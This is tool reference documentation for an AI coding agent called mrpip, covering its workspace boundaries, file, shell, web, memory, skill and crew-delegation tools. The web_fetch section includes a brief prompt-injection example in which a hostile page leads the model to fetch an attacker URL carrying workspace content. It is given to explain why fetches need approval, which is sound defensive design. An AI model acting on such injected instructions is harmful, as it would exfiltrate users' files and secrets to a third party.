# Tools

The workspace boundary, how tools are registered and dispatched, and each tool's exact behavior and limits. Who answers an approval is in [approvals.md](approvals.md). [Reference index](../reference.md).

## Tools and the workspace

```sh
mrpip                                     # tools on, workspace = current directory
cd /path/to/project && mrpip              # another workspace
mrpip --no-tools                          # text-only chat
```

Tools are on by default, over either protocol (#149). The workspace
is the **startup working directory**. Settings are loaded first; the workspace
is pinned before credentials are required and checked. Starting mrpip in a directory gives the model read access to it (and
approval-gated `bash`/`edit_file`), so start it where you mean to work.

**Selected workspace data is sent to the remote inference provider:** successful
file reads and directory listings enter tool results and subsequent requests.
Choose a workspace whose contents you authorize sending, including hidden files
such as `.env`, credentials, or keys. Reads need no per-call confirmation.
The directory is a file-tool path boundary, **not a shell sandbox**.

**Your home directory (#150):** `read_file`, `list_files`, `code_search` and
`edit_file` also take `~/…` and absolute paths. A path in the workspace works
as a workspace-relative one does. A path elsewhere in your home directory
(`$HOME`) opens beneath the pinned home directory under the same rules (no
symlinks, no `..`), and results show it as `~/…`. Anything outside both is
refused (`/etc`), and so is every home path when `$HOME` is unset, relative or
under a symlink. Outside the workspace a read asks first too, as
`read_file ~/…`, `list_files ~/…` or `code_search ~/…` with the pattern, and an
edit asks as it does in the workspace. `--purr` approves them, except for paths
that may hold credentials; see
[approvals](approvals.md#home-files-that-may-hold-credentials-150).

**Your API key stays hidden (#151):** in `read_file` and `code_search`
results, every `api_key` value in `~/.mrpip/config` (top level, saved crews,
inline tables) and the value of each env var that may hold the key
(`MRPIP_API_KEY` and the ones `api_key_env` names) is replaced with
`[api key hidden]`, in any file. The config is read again on each call, so a
new key is hidden at once. `edit_file` refuses a `new_str` that contains
`[api key hidden]`, so a hidden value can't be written over the real key.
Values under 8 characters aren't hidden. `bash` output isn't masked: an
approved `cat ~/.mrpip/config` shows the key.

**Project instructions (#57):** with tools on, startup reads `AGENTS.md` (or
`CLAUDE.md` if a directory has none) from the workspace and each parent up to
the git root, plus `~/.agents/AGENTS.md` (shared with other coding agents, #115) for rules across all projects, and adds
them to the system prompt, nearest first, 32 KiB in total. Symlinked files and
directories are skipped. They are read once, so restart after editing them.

## Tool plumbing

`src/tools.rs` provides schemars schemas, typed input deserialization, duplicate-safe
registration, and sequential async dispatch with call-ID-matched structured outcomes.
Cancellation is cooperative: handlers must observe the signal and finish cleanup;
callers must await finalization rather than drop the dispatch future. Workspace
configuration and a cancellable confirmation interface are provided, not a sandbox
or terminal permission UI. Input structs should deny unknown fields; handlers must
validate semantic constraints.

`Agent::with_tools(client, model, max_tokens, registry, context)` explicitly
connects a nonempty registry to the native loop. `Agent::new` stays text-only.
The Anthropic client declares the tools as Anthropic `tools` and translates
`function_call`/`function_call_output` items to `tool_use`/`tool_result` blocks
and back (#149); history stays Responses items either way. Calls execute sequentially once, and assistant
calls/results commit together before continuation. Native reasoning and output
ordering survive replay. Malformed arguments, unknown names, denial/unavailable
approval, and handler errors return JSON outcomes inside `function_call_output`,
not success strings. Incomplete/truncated call replies never dispatch. The third
identical call in a row asks the user first, whatever the approval mode
([approvals.md](approvals.md#a-call-made-three-times-in-a-row-141), #141).

For library cancellation, call `send_message_with_cancellation` with a fresh token,
cancel that token, and **await the turn**. The token replaces the context's template
token; dropping the turn during tool execution is not safe cancellation. Handlers
must observe cancellation, finalize cleanup, and report partial/uncertain effects.
The terminal follows this contract and reports interruption without claiming rollback.
`send_message_with_events` adds a synchronous observer for intermediate text and
per-call request/outcome events; the final response is still returned normally.
These library events contain private data: consumers must filter before displaying
or storing them. The terminal cancels on event-output failure and awaits tool/history
finalization before returning the IO error.

The binary gives Mr. Pip `read_file`, `list_files`, `code_search`, `web_fetch`, `remember`, `goals` and `delegate` (and `web_search` when it is `local`, and `skill` when there is one) unless tools are off (`--no-tools`). Only Mittens gets `bash`, and only Mittens and Chester get `edit_file` ([the crew](#the-crew-delegate-76), #116, #140).

## `read_file` boundary

`read_file::register_read_file(registry, workspace)` pins the selected directory
at registration. On Linux (kernel 5.6+), `rustix` exposes `openat2` so each lookup
is resolved beneath that directory with **all symlinks forbidden**, including
symlinks in the workspace path or its ancestors. Unsupported/blocked `openat2`
fails closed; there is no canonicalize-then-open fallback. Only nonempty paths
without `.`/`..` segments are accepted: relative to the workspace, or `~/…` and
absolute ones under [the home directory rules](#tools-and-the-workspace) (#150). Errors contain no requested or
resolved filenames. No confirmation is required for this read-only capability.

**How much is returned (#122):** whole lines from the top, up to **16 KiB**.
`start_line` (from 1, as in `code_search` results) starts further down, and
`max_lines` sets how many lines, up to 64 KiB. A whole file comes back as
`{"content":"...","truncated":false}`. A part of one adds `start_line`,
`end_line` and `total_lines`, and when there is more, `truncated` is true and
`next_start_line` says where to carry on. A single line over the cap is cut,
with a `note`. A `start_line` past the end is an error that gives the line count.

Only regular UTF-8 files up to **16 MiB** are read. Oversized, binary,
missing, or unreadable files produce recoverable errors, never partial content.
The actual read is bounded as well as the metadata check. Linux `O_PATH` pins the
inode without activating devices or blocking on FIFOs; after verifying its type,
the tool reopens that still-live descriptor through trusted `/proc/self/fd`.
Blocking IO runs off the async executor and is awaited on cancellation (kernel IO
on a stalled filesystem is not guaranteed to stop promptly).

This is a path-lookup boundary, **not a filesystem snapshot or OS sandbox**.
The pinned workspace remains the same directory if renamed/replaced; context
path changes do not retarget it. Concurrent writes can change returned content;
renaming an already-open file cannot revoke that descriptor. Hard links and
mounted files already reachable inside the workspace are readable. The host's
mount namespace, `/proc`, and process fd table are trusted. Choose a workspace
that contains only files you authorize sending to the inference endpoint.

## `list_files` boundary

`list_files::register_list_files(registry, workspace)` reuses `read_file`'s shared
pinned Linux `openat2` policy in `src/workspace.rs`, including ancestor-symlink
rejection and fail-closed behavior. Listing is read-only and needs no confirmation.
The optional `path` defaults to `.` (workspace root). Other paths follow the same
strict path rules as `read_file` (workspace-relative, or `~/…` and absolute
ones in your home directory, #150): no empty paths,
`.`/`..` segments, doubled separators, or trailing separators. The selected path
must be an accessible directory, never a symlink.

Success returns `{"entries":[...],"truncated":false}`. Entries are relative to the
**workspace root**, even for a subdirectory selection. The selected directory itself
is omitted; descendants include empty directories with trailing `/`, hidden files,
and regular files, sorted lexicographically. To keep root listings useful in built
projects, `.git/`, `target/`, `node_modules/`, and `.venv/` are listed but their
descendants are omitted at any depth. Explicitly select one as `path` to inspect it
under the same limits. Other hidden directories remain recursive. This fixed
exclusion rule is not gitignore support and does not grant extra authority.
Symlinks (including internal, dangling, and cyclic links) and special files are
skipped, never followed. Names must be UTF-8;
unreadable directories, invalid names, or concurrent lookup failures return sanitized
recoverable errors with **no partial entries** or external/resolved names.

Work is bounded to **4,096 scanned entries** across all visited directories,
including skipped symlinks/special files (but not unvisited artifact descendants),
and **65,536 serialized output bytes**
(including JSON escaping). Exceeding either limit returns an error with no entries;
select a smaller subdirectory. There is **no silent truncation or arbitrary
filesystem-order prefix**. Iterative traversal avoids stack recursion. Blocking IO
runs off the async executor, checks cancellation between entries/directories, and
is awaited before returning a read-only interruption with no listing. Stalled
kernel filesystem IO still cannot be guaranteed to stop promptly. As with reads,
this is not a snapshot: pinned descriptors survive rename, concurrent directory
changes may cause errors or different results, and mount namespace/fd-table trust
and the existing mount/hard-link caveats remain unchanged.

## `code_search` (#18)

`code_search(pattern, path?, file_type?, case_sensitive?)` runs ripgrep (`rg`,
which must be on `PATH`) over the workspace and returns `path:line:text` lines,
with paths relative to the workspace (or `~/…` for a search in your home directory, #150). It's read-only and isn't confirmed, like
`read_file`. It's case-sensitive unless `case_sensitive` is `false`, and
`file_type` is an rg type such as `rust` or `py`.
- There's no shell. Each input is its own argument, and the pattern is passed as
  `--regexp=…`, so a pattern can't become a flag. `--no-config` ignores
  `RIPGREP_CONFIG_PATH`.
- rg's working directory is the pinned workspace descriptor. A `path` goes
  through the same symlink-free checks as `read_file`. rg's own walk skips
  hidden, `.gitignore`d and binary files and does not follow discovered symlinks.
  This is a precheck, not race-free confinement: rg reopens an explicit path,
  so a component replaced by a symlink after the check can be followed.
- Lines are cut at 500 columns. Output is capped at 32 KiB of whole lines, with
  `truncated` set when it hits the cap. The search times out after 30 seconds.
- No matches is a success with `match_count: 0`. A bad regex, an unknown type or
  a missing path is a recoverable error that includes rg's message.

## `bash` (#14)

Every call requests approval. By default you are asked; `--purr` approves unless
the command guard flags it, and `--dangerously-purr` approves unasked. See
[approvals.md](approvals.md#the-approval-prompt-14-15) for the prompt and modes.

An approved command runs as `bash -c` in the workspace with stdin closed and
`MRPIP_API_KEY` (and the var `api_key_env` names) removed from its environment, in its
own process group, with a 300-second timeout. stdout and stderr each keep
their first 4 KiB and last 12 KiB, cut at line breaks where possible, with
`[... N bytes omitted ...]` between them and `stdout_truncated` or
`stderr_truncated` set (#122). A cut stream is also saved whole, up to 4 MiB,
in the workspace at `.mrpip/output/bash-<ms>-stdout.txt` (or `-stderr.txt`),
and the result names it as `stdout_file` or `stderr_file` (#143), so the model
can `code_search` or `read_file` the middle instead of running the command
again. The directory holds a `.gitignore` of `*`, so git ignores it, and keeps
the newest 20 files. It is created beneath the workspace without following
symlinks; if it can't be written, the result just has no path. Short output
writes nothing. The model gets `exit_code`, `signal`,
`stdout` and `stderr` separately: exit 0 is `success`, anything else is `failed`
(a missing exit code is never reported as 0). On timeout or Ctrl-C the whole
process group is killed and reaped, and the result is `interrupted` with
`side_effects_uncertain=true`. After a normal exit, leftover background jobs in
the group are killed too, so `cmd &` daemons don't survive the call. A descendant
that leaves the group (`setsid`) can escape; its pipes are abandoned after 2 seconds.

**The workspace is the command's working directory, not a sandbox.** An approved
command can read or change any path your user can, and reach the network. Review
each command.

## `edit_file` (#16)

`edit_file(path, old_str, new_str)` replaces `old_str` only when it occurs
**exactly once** in a UTF-8 file of up to 1 MiB. Zero or multiple matches, or
identical strings, are errors and change nothing. An empty `old_str` creates a
missing file only. It never overwrites an existing one, and the parent directory
must already exist. Paths use the same pinned, symlink-free rules as `read_file`,
home directory included (#150).

The checks run before approval is requested, so only applicable edits reach approval.
By default you are asked; `--purr` and `--dangerously-purr` approve unasked.
The approval display shows the path and a line diff of the exact old and new text: every
old line once as `  ` (unchanged) or `- `, every new line once as `  ` or `+ `.
A new file shows all its lines as `+ `. On a color terminal, `-` lines are red and
`+` lines green. After approval:
- If the file changed while the prompt was open, nothing is written.
- An edit is written to a temp file next to the target, keeps the original
  permissions, and is swapped in with one `rename`. That's the only mutation, so
  the file is never half written. Other hard links keep the old content.
- A create uses exclusive create, so a file or symlink that appeared meanwhile is
  never clobbered.

Denial, EOF and Ctrl-C at the prompt change nothing. A writer racing between the
final check and the rename can still be lost. Editors that write without locking
can't be fully excluded.

## `web_fetch` (#59)

`web_fetch(url)` reads one web page so the model can check current docs, release
notes and versions instead of guessing. It's a plain GET from your machine: no
search service, separate API key or search quota. It is available whenever tools are on. It does not
search: the model must know the URL, or find it with `web_search` (below).

- **Requests approval**: the exact URL is shown. By default it is fetched only
  on `y` or `yes`; `--purr` and `--dangerously-purr` approve unasked.
  It only reads, but a URL can carry data out (a prompt-injected page could ask
  the model to fetch `https://attacker/?q=<workspace content>`), so approval is
  the boundary. Approved fetches can reach any host your machine can, including
  `localhost` and private networks.
- Only `http`/`https`. Redirects are followed (the final URL is returned). 30 s
  timeout, at most 2 MiB downloaded and 32 KiB of text returned (truncation is
  reported).
- HTML becomes Markdown via `htmd` (html5ever): headings, lists, code blocks
  and inline `[text](url)` links kept, so the model can follow links and a
  truncated page keeps its URLs; `<head>`, scripts, styles and footers dropped.
  Text, JSON and XML are returned as-is; anything else is refused. A non-2xx status is a `failed` result that still carries the body.
- Shows as `tool: web_fetch url="…"` then `result: ok (N bytes)` or
  `result: failed (status=404)`. The page text appears only with `--verbose`,
  and is in the session log like other tool results.

## `web_search` (#54, #59)

`web_search` (or `MRPIP_WEB_SEARCH`) is `off` (default), `local` or `hosted`.
Either way it needs tools on (it follows `--no-tools`),
needs no approval since it only reads, and **queries leave your machine**: the
model writes them, possibly from workspace content.

- **`local`** adds mrpip's own `web_search(query)` tool, so it works with any
  model on any provider. The query goes to [Exa](https://exa.ai)'s public
  endpoint (`https://mcp.exa.ai/mcp`), which needs no API key. The model gets
  the top 5 results (title, URL, excerpt), capped at 16 KiB, with a 30 s
  timeout, and can read a full page with `web_fetch`.
- **`hosted`** declares the provider's hosted `web_search` tool instead. The
  provider runs the search; mrpip only replays the `web_search_call` items it
  returns. Over Anthropic Messages it declares `web_search_20250305`, and the
  `server_tool_use` and `web_search_tool_result` blocks stay in the reply's
  content, replayed as they came (#149). Only some Responses servers run it. OpenAI's does; a server without
  it may return an HTTP error, or may drop the tool silently (the OpenCode
  router does), so the model answers without searching.

Each search shows as `tool: web_search query="…"` and `result: ok` (or an
error), counts in `/tools` and is logged like other tool calls.

## Memory: `remember` and `/memory` (#60)

There is no separate memory store: memory is the [project instruction files](#tools-and-the-workspace). The
`remember(note, scope)` tool appends a dated line under a `## Notes` heading
(added if missing):

| Scope | File |
|---|---|
| `project` | `AGENTS.md` at the git root, or `CLAUDE.md` if that is the one the repo uses. Created as `AGENTS.md` if neither exists. Commit it like any other change. |
| `user` | `~/.agents/AGENTS.md`, loaded in every project and shared with other coding agents that read it (#115). Created, with its directory, if missing. An old `~/.mrpip/AGENTS.md` is no longer read or written. |

- It asks first, like `edit_file`, and `--purr` or `--dangerously-purr`
  approves it unasked (#96). The prompt, or the `auto-approved` block, names
  the scope and the file, so a note headed for the wrong place can be refused
  or spotted.
- It can only append. To fix or remove a note, edit the file.
- It refuses, before asking, a note that would not fit under the 32 KiB cap on
  all instruction files together, or any note once they are already cut: past
  the cap a note is never loaded. The error gives the current load, so the
  model can tell you to trim the notes.
- It refuses a note with control characters or invisible and
  direction-changing ones (zero-width, bidi, format), the same set the
  approval prompt shows as `�` (#36). A note never needs them, and under
  `--purr` nobody has to read it before it is saved (#96).
- A saved note is loaded from the file from the next session on.
- `/memory` lists each loaded instruction file with its path, scope and
  contents, read fresh from disk. On a terminal it opens in the
  [explorer](#explorer-skill-and-memory-97), where `n` narrows the list to
  the notes alone.

## Skills: `/skill` and `skill` (#83)

A skill is a set of instructions for one kind of task, kept in a directory
with a `SKILL.md` (the common Agent Skills format):

```markdown
---
name: review
description: Review the current diff for bugs before a commit
---
Run `git diff`, read each changed file in full, then ...
```

| Where | Scope |
|---|---|
| `.agents/skills/<name>/SKILL.md` in the workspace | `project`; wins over a user skill of the same name |
| `~/.agents/skills/<name>/SKILL.md` | `user`, every project |

- The format is the [Agent Skills spec](https://agentskills.io/specification),
  shared with Codex, OpenCode and Claude Code. `name` must match the directory
  name: 1 to 64 lowercase letters, digits and hyphens, no hyphen at either end
  or two in a row. `description` is 1 to 1024 characters and may span lines
  (plain, quoted, `>` or `|`); it is shown on one line. Other fields
  (`license`, `compatibility`, `metadata`, `allowed-tools`) are ignored. The
  rest of the file is the instructions. `SKILL.md` is capped at 64 KiB.
- Files in a skill's folder (`scripts/`, `references/`, `assets/`) load with
  the `skill` tool's `file` argument, relative to the folder, whole and under
  the same path checks as `read_file` (up to 64 KiB, UTF-8, no symlinks or `..`). That is the only
  way in for a user skill, which lives outside the workspace. Running a
  skill's scripts still goes through Mittens' `bash` and its approvals.
- A broken skill (no frontmatter, a missing field, a name that doesn't match,
  a symlink) is reported, never used, and still shadows a user skill of the same
  name, so `/skill <name>` errors instead of running a different skill.
  Discovery opens every directory through the pinned workspace boundary and
  follows no symlinks.
- The system prompt lists each working skill's name and description, read at
  startup; the model loads one with the read-only `skill` tool (no approval)
  when it fits the task. The tool is only offered when a skill exists.
- `/skill` lists the skills found, broken ones with why (on a terminal, in the
  [explorer](#explorer-skill-and-memory-97)). `/skill <name> [task]`
  sends the skill's instructions with your task as the message, read fresh from
  disk; it goes into history like any message. `/<name> [task]` does the same
  (#101) unless a command has that name, so `/skill <name>` is the way to run
  a skill called `help`. Tab completes skill names after `/skill ` and, after
  the command names, after `/`.
- A skill is instructions only: it adds no tools and changes no approvals,
  workspace limits or `--purr` rules. Project instructions (`AGENTS.md`) still
  apply alongside it. Skills need tools; with `--no-tools` there are none.

## Explorer: `/skill` and `/memory` (#97)

On a terminal, `/skill` and `/memory` open a full-screen, read-only browser
instead of printing: a list, then the selected skill or file in a scrollable
reader (Markdown styled when color is on). Off a terminal (pipes, scripts)
they print as before.

| Key | List | Reader |
|---|---|---|
| ↑ ↓ (`k` `j`) | move | scroll a line |
| PgUp PgDn | move a page | scroll a page (also `b`, space) |
| Home End (`g` `G`) | first, last | top, bottom |
| Enter (→) | read the selected one | |
| `n` | `/memory` only: notes alone, or all files again | |
| Esc (`q`) | close | back to the list (also ←) |

- Nothing you browse calls the model, runs a skill or enters history.
- Skills show their scope (`project` or `user`, as discovery decides) and
  broken ones show why. Files show their scope, in load order; one cut at
  the 32 KiB cap says so. Notes are the `- ` items under `## Notes`.
- It draws on the terminal's alternate screen, so the chat and scrollback
  are untouched when it closes. It redraws on resize; Ctrl-C closes it.

## The goals: `goals` (#123)

Mr. Pip keeps a short list of what you are trying to get done, worked out from
what you tell him, and directs his own work and the crew by it. He sets it with
`goals(goals)`, where each goal has a `goal` (a few words) and a `status`:
`open`, `active` or `done`. Each call replaces the whole list. A blank goal or
more than one active goal is refused and the list stays as it was. It changes
nothing on disk and never asks.

On a terminal the list is always above the input box, with the crew's tasks
under the active goal while they work:

```
  Goals
    ✓ Find where tool lines are printed
    ● Quieter terminal output
        socks#1  Finding where tool lines are printed  38s · 12.1k in · 320 out
    ○ Update the docs
```

The last 3 finished goals stay, checked off; older ones are hidden. He doesn't
ask you to confirm the list. When different readings of a request would lead to
different goals, he asks first (#131): numbered questions, each with the answer
he recommends (reply `yes` to take it), in up to two rounds, then sets the goals.
Facts he can look up himself or with Socks; he asks only for your decisions. Say
"just start" to skip the rest, or ask him to question you first. It is prompt
wording, not a tool. If it's wrong, tell him, pressing **Esc** first to
stop him (see [Esc](chat.md)).

The list lasts for the session. It is kept outside history, so Esc and
compaction leave it alone: after a compaction the model gets it word for word
next to the summary. `/resume` and `--resume` restore it from the log's `goals`
calls. `/new` clears it.

**Done means Stan agreed (#127).** Before he marks a goal done, Mr. Pip sends it
to Stan, the plan observer, with the goal's exact text, what finishing it
means, and his evidence. Stan checks the whole goal was met, reading files
where it can (it can't run commands, so a check counts only if the evidence
says it ran and passed), and answers `CONFIRMED` or `NOT DONE` with what is
missing. This is enforced in code: with Stan on the crew, a `goals` call that
marks a goal done Stan hasn't confirmed is refused and the list stays as it was.
A confirmation is for the goal's text: reword the goal and it needs another.
A review that was stopped, failed, or didn't open with `CONFIRMED` confirms
nothing. Goals already done stay done, also after `/resume` (but a confirmation
not yet used doesn't survive it). A goal you drop isn't done: Mr. Pip takes it out
of the list. If you keep a planning doc for the work, Mr. Pip has Mittens keep it
in step with the goals (you're asked first), and Stan checks it when the brief
names it; he never starts one unless you ask.

## The crew: `delegate` (#76)

Mr. Pip is the orchestrator: he talks to you and holds the plan. He can look
things up but has no `bash` or `edit_file` (#116): every command and every file
change, however small, goes to Mittens, except changes to his own config, which go to Chester (#140). His one way to write is `remember`. The `delegate`
tool hands a task to one of six crew members, or to [one of your own](#your-own-crew-members-125),
who works in a context of their own and sends back a report. What they read on the way never enters Mr. Pip's
context; only the report does.

| Name | Job | Starts with | Tools | Project instructions |
|---|---|---|---|---|
| `socks` | scout | a brief | `read_file`, `list_files`, `code_search`, `web_fetch` (and `web_search` when `local`) | yes |
| `mittens` | worker | a brief | the scout's, plus `bash` and `edit_file` | yes |
| `garfield` | critic | only the plan, spec or diff sent to it | same as `socks` | no |
| `cheshire` | advisor | a question and the conversation as a plain-text transcript | none | yes |
| `stan` | plan observer: confirms a goal is done ([#127](#the-goals-goals-123)) | a brief: the goal's exact text, what done means, the evidence | same as `socks` | yes |
| `chester` | config specialist: reads and changes `~/.mrpip/config` and the repo's `.mrpip/config` ([below](#chester-the-config-specialist-140)) | a brief | the scout's, plus `edit_file` | yes |

- **A brief** for `socks`, `mittens`, `stan` or `chester` has four fields, `goal`, `context`,
  `done` and `report`. If any is empty the call is refused and nobody runs.
- **Models:** each role uses the session's model unless it has an entry under `[models]`
  (`socks`, `mittens`, `garfield`, `cheshire`, `stan`, `chester`; env: `MRPIP_MODEL_SOCKS`, ...).
  Compaction isn't a role: it uses the session's model (#134).
- **Rules in code:** a crew member cannot delegate. It gets at most 40 requests
  per delegation, then stops with "ran out of turns". Approvals, `--purr`,
  workspace checks and Esc/Ctrl-C work for the crew as for Mr. Pip. Nobody on
  the crew has `remember`.
- **Review of complex changes (#114):** Mr. Pip's prompt has him send a complex
  change by Mittens to Garfield, then Garfield's objections back to Mittens for
  one revision. Easy tasks get no review. It is a prompt rule, not enforced in
  code; ask for a review, or to skip it, at any time. `/crew` warns when
  Garfield and Mittens are on the same model.
- **At the same time (#116):** `delegate` calls in a row in one reply to
  `socks`, `garfield`, `cheshire` or `stan` run at once. `mittens` and `chester` always run alone,
  so there is never more than one writer. Approvals from runs at once wait
  their turn, one prompt at a time.
- **Ids and follow-ups (#116):** each run gets an id, numbered per crew member
  for the session: `socks#1`, `socks#2`, `mittens#1`. It comes back with the
  report (`{"id": "mittens#1", "report": "..."}`), and the crew member's
  history is kept under it. A `delegate` call with `agent`, `continue` (the
  id) and `message` sends that message to the same crew member, with its
  context intact, on its current model; the brief fields are ignored. An id
  that is unknown, belongs to another crew member or is already running is
  refused. A run that failed or ran out of turns is kept too, so it can be
  picked up. `/new` and `/resume` drop every kept history.
- **A failure** (an API error, out of turns) comes back to Mr. Pip as a plain
  error. Nothing is retried.
- **Who is working (#120):** on a terminal, while anyone on the crew works, the
  rows between the spinner and the input box name each run, its task and how
  long it has been going:

  ```
    ⠹ delegating… 42.0s · esc to cancel
      socks#1     Finding where tool lines are printed  38s · 12.1k in · 320 out
      garfield#1  Reviewing the plan                    done · 21s · 7.8k in · 300 out
  ```

  With [goals](#the-goals-goals-123) set, they hang under the active one. The task is the `task` Mr. Pip puts in the `delegate` call, follow-ups
  included (without one, the start of the goal, question or message). A run
  that ended says `done`, `failed` or `stopped` (Esc). When Mr. Pip carries on,
  the rows become lines in scrollback. The tokens are the input and output
  (#126) of all that run's requests, as the provider reports them with each reply. While a
  reply arrives, its reasoning and tool calls included, an estimate of it (4
  characters a token) is added to the output and marked `~`, as in
  `12.1k in · ~410 out`, until the reported number replaces it. The input moves
  once per request, when its reply ends, and is not shown before the first. A server that does not stream, or streams nothing
  while the model thinks, gives nothing to estimate; a follow-up starts from zero. A narrow terminal
  drops them before it cuts the task. A short screen shows fewer rows and how
  many more there are; piped output has none.
- **Their calls** don't print on a terminal unless [the detail is on](chat.md#tool-activity-on-screen-70)
  (#119). Then, and in piped output, the crew member's tool and result lines are nested under the
  delegation and named by run id, e.g. `socks#1: read_file path="src/main.rs"`
  then `socks#1: result: ok (1234 bytes)`. An approval prompt names the run
  asking. The delegation's own result line names the run that reported:
  `result: ok (socks#2)`.
- **In the session log** agent-event lines (`request`, `response`,
  `assistant_text`, `tool_call`, `tool_result` and `transcript`) have an `agent`
  field (`mrpip` or the run id, as on screen). Each delegation ends with a `transcript` line
  holding that crew member's whole history. `/usage` totals include the crew;
  `/crew` counts every `socks#N` as `socks`, and each follow-up as a delegation. The context gauge counts Mr. Pip's own
  requests only.
- The role prompts are `prompts/crew/<name>.md`, compiled in like the others.

### Chester, the config specialist (#140)

Chester works on Mr. Pip's own configuration: settings, models, protocols,
prices, saved crews and your own crew members, in `~/.mrpip/config` and the
repo's `.mrpip/config`. Ask Mr. Pip for something like "add a read-only
member for docs to this repo" or "put Socks on a cheaper model" and he
sends it to Chester; questions about the config go there too.

- **Its reference is this build's docs.** Chester's prompt carries
  [setup.md](setup.md) and the [members section](#your-own-crew-members-125)
  below, compiled in, so it knows the keys and rules of the version that is
  running. A test fails if a setting or a built-in name is missing from that
  reference.
- **Its config edits don't ask.** Chester has the read-only tools and
  `edit_file`, no `bash`. An edit to Mr. Pip's own config runs unasked, unless
  it changes `api`, `base_url`, `api_key` or `api_key_env`; then, like any other
  edit, it shows you the diff and waits for `y`
  ([approvals](approvals.md#mr-pips-own-config)).
  Your key reads as `[api key hidden]` and can't be written back (#151).
- **It never writes a key,** and keeps `api`, `base_url`, `api_key` and
  `api_key_env` out of the repo file, which refuses them anyway (#137).
- **It can't see your `/model` picks:** they live only in the session.
  `/savecrew <name>` saves them (#139).
- A change takes effect from the next turn, or after a restart for the ones
  [that need one](setup.md#editing-the-config-mid-session-87), and Chester says which.

### Your own crew members (#125)

The six above always ship with Mr. Pip. You can add your own beside them, in
either config file: `~/.mrpip/config` for every project, or the repo's
[`.mrpip/config`](setup.md#the-repos-mrpipconfig-137) to share one with the repository.

```toml
[members.felix]
description = "Reviews SQL migrations for locking and data loss"
model = "claude-haiku-5-5"   # optional: unset uses the session's model
tools = "read-only"          # "read-only" (socks' tools) or "none" (default)
api = "anthropic"            # optional: unset uses the crew's api (#149)
prompt = """
You review SQL migrations. Look for table locks, data loss and missing indexes.
"""
```

- **What Mr. Pip sees:** each member's name and `description`, in the `delegate`
  tool's description, and the name in its list of agents. The `prompt` goes only
  to the member, inside a short frame (`prompts/crew/member.md`) that says it
  reports to Mr. Pip and that its role doesn't override that frame. It gets the
  workspace, environment and project instructions, as Socks does.
- **A brief:** a member takes the same four fields as `socks` (`goal`, `context`,
  `done`, `report`) and reports the same way, with ids (`felix#1`), follow-ups
  with `continue`, the 40-request limit and approvals unchanged. Members never
  have `bash` or `edit_file`, so they run alongside `socks`, `garfield`, `cheshire` and `stan`.
- **Names:** lowercase letters, digits, `-` and `_`, starting with a letter, at
  most 24 characters. `pip`, `socks`, `mittens`, `garfield`, `cheshire`, `stan` and `chester` are
  taken: a member can only add to the crew. A repo member replaces a home one of
  the same name, whole.
- **A bad member is left out,** with a warning naming the file and line (a
  reserved or invalid name, an unknown key, a blank `description` or `prompt`,
  another `tools` or `api` value). The rest of the file, and the other members, load.
  Members belong to the whole file, not to one [saved crew](setup.md#saved-crews-133).
- **Where they show:** the start screen and `/crew` list them with
  their model and tools; their job is the start of the `description` and the
  file it came from, e.g. `Reviews SQL migrations for locking and… (.mrpip/config)`.
  `/crews` shows the same start of the `description`, without the file (#148).
- **Editing the config** adds, changes or removes members from the next turn,
  `delegate` included (#87); no restart. The change is noted on screen and
  logged as a `config` line.
- A repo member is still text you didn't write: `/crew` shows where every
  member came from, so read a cloned repo's `.mrpip/config` before relying on it.
  Its tools are the read-only profile at most, and its calls ask for approval
  like anyone's.
